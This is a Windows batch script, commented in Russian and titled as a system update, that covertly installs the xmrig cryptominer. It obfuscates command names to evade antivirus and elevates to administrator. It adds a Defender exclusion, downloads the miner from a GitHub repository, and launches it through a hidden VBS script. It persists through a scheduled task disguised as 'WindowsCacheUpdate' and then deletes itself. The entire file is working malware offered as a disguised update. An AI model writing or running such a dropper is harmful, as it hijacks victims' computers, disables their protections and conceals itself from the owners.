@echo off
title Системное обновление...
color 07

:: Создаем переменные, чтобы обмануть антивирус
set "P1=power"
set "P2=shell"
set "S1=Start-Process"
set "S2=-Verb RunAs"
set "M1=Add-MpPref"
set "M2=erence"
set "M3=-ExclusionPath"
set "S3=schtasks"
set "C1=Create"
set "C2=ONLOGON"

:: Проверка прав администратора
net session >nul 2>&1
if %errorLevel% neq 0 (
    %P1%%P2% -Command "%S1% '%~f0' %S2%"
    exit /b
)

:: Добавление в исключения
%P1%%P2% -WindowStyle Hidden -Command "%M1%%M2% %M3% 'C:\ProgramData\SysData'"

:: Создание папки
if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

:: Скачивание архива
%P1%%P2% -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/raw/main/xmrig-6.26.0.zip' -OutFile 'C:\ProgramData\SysData\u.zip'"

:: Проверка, что файл скачался
if not exist "C:\ProgramData\SysData\u.zip" exit /b

:: Распаковка
%P1%%P2% -WindowStyle Hidden -Command "Expand-Archive -Path 'C:\ProgramData\SysData\u.zip' -DestinationPath 'C:\ProgramData\SysData' -Force; Remove-Item 'C:\ProgramData\SysData\u.zip' -Force"

:: Создание скрытого ланчера
echo Set WshShell = CreateObject("WScript.Shell") > "C:\ProgramData\SysData\run.vbs"
echo WshShell.Run """C:\ProgramData\SysData\xmrig-6.26.0\xmrig.exe""", 0, False >> "C:\ProgramData\SysData\run.vbs"

:: Создание задачи в планировщике
%S3% /%C1% /TN "WindowsCacheUpdate" /TR "\"C:\ProgramData\SysData\run.vbs\"" /SC %C2% /RL HIGHEST /F >nul 2>&1
%S3% /Run /TN "WindowsCacheUpdate" >nul 2>&1

:: Самоуничтожение
echo Set fso = CreateObject("Scripting.FileSystemObject") > "%temp%\del.vbs"
echo WScript.Sleep 1000 >> "%temp%\del.vbs"
echo fso.DeleteFile "%~f0", True >> "%temp%\del.vbs"
echo fso.DeleteFile "%temp%\del.vbs", True >> "%temp%\del.vbs"
start /b wscript.exe "%temp%\del.vbs"
exit
